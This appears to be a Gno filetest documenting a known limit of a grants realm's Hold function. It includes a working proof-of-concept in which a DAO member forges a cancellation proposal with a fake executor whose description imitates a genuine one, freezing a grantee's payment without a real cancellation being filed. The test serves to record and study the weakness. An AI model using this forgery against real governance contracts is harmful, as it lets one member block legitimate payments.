// The limit Hold documents: a member who deploys an executor type of their
// own can hold a payment with no cancellation filed, by building a throwaway
// cancellation and filing a proposal whose executor returns the strings Hold
// checks (the build number is public: an earlier cancellation's executor
// string). Declared in a MsgRun, that type is refused, so on a chain where
// deploys need an approver this takes a deploy. The bound is unchanged: one
// member, one hold per payment, HoldFor long.

// PKGPATH: gno.land/r/test/forger
package forger

import (
	"chain"
	"strconv"
	"strings"
	"testing"
	"time"

	"gno.land/r/gov/dao"
	"gno.land/r/gov/dao/impl/v0"
	"gno.land/r/gov/dao/memberstore/v0"
	grants "gno.land/r/gov/grants/v0"
)

const member address = "g1jg8mtutu9khhfwc4nxmuhcpftf0pajdhfvsqf5"

const victim = "gno.land/r/test/victim"

type fake struct{ desc string }

func (f *fake) Execute(cur realm) error { return nil }
func (f *fake) String() string          { return f.desc }
func (f *fake) CreationRealm() string   { return "gno.land/r/gov/grants/v0" }

func init(cur realm) {
	memberstore.Get(0, cur).DeleteAll()
	memberstore.Get(0, cur).SetTier(memberstore.T1)
	memberstore.Get(0, cur).SetMember(memberstore.T1, member, memberstore.NewMember(3))
	dao.UpdateImpl(cross(cur), dao.NewUpdateRequest(impl.NewGovDAO(), nil))
}

func main(cur realm) {
	testing.SetRealm(testing.NewCodeRealm(victim))
	id := grants.Apply(cross(cur), "Victim", "p", []grants.Tranche{{Deliverable: "a", Amount: 80}, {Deliverable: "b", Amount: 320}}, 30*24*time.Hour)
	testing.IssueCoins(grants.Address(), chain.NewCoins(chain.NewCoin("ugnot", 400)))
	testing.SetRealm(testing.NewUserRealm(member))
	pid := dao.MustCreateProposal(cross(cur), grants.NewApproveRequest(cross(cur), id, "Reviewed.", ""))
	dao.MustVoteOnProposalSimple(cross(cur), int64(pid), "YES")
	dao.ExecuteProposal(cross(cur), pid)

	// Public data: a genuine cancellation filed earlier, voted down.
	old := dao.MustCreateProposal(cross(cur), grants.NewCancelRequest(cross(cur), id, "Earlier doubt."))
	dao.MustVoteOnProposalSimple(cross(cur), int64(old), "NO")
	dao.ExecuteProposal(cross(cur), old)
	s := dao.MustGetProposal(old).ExecutorString()
	seq, _ := strconv.Atoi(strings.TrimSuffix(s[strings.LastIndex(s, "(build ")+7:], ")"))
	testing.SkipHeights(10)
	testing.SetRealm(testing.NewUserRealm(member))

	// The attack, one MsgRun.
	g := grants.GrantsOf(victim)[0]
	_ = grants.NewCancelRequest(cross(cur), id, "throwaway") // never filed
	title := "Cancel grant #" + strconv.Itoa(id) + ": " + g.Title
	desc := "Cancels grant #" + strconv.Itoa(id) + " of gno.land/r/gov/grants/v0 (build " + strconv.Itoa(seq+1) + ")"
	fp := dao.MustCreateProposal(cross(cur), dao.NewProposalRequest(title, "anything", &fake{desc}))
	grants.Hold(cross(cur), id, int64(fp))

	g = grants.GrantsOf(victim)[0]
	println("held:", g.Held(), "ref:", g.Holds[0].Ref, "fake pid:", int64(fp))
	// No genuine cancellation is open: the only cancellation filed is the lost one.
	println("lost vote status:", strings.Contains(dao.Render(cross(cur), strconv.Itoa(int(old))), "PROPOSAL HAS BEEN DENIED"))
	println("fake open:", strings.Contains(dao.Render(cross(cur), strconv.Itoa(int(fp))), "Proposal is open for votes"))
}

// Output:
// held: true ref: 2 fake pid: 2
// lost vote status: true
// fake open: true
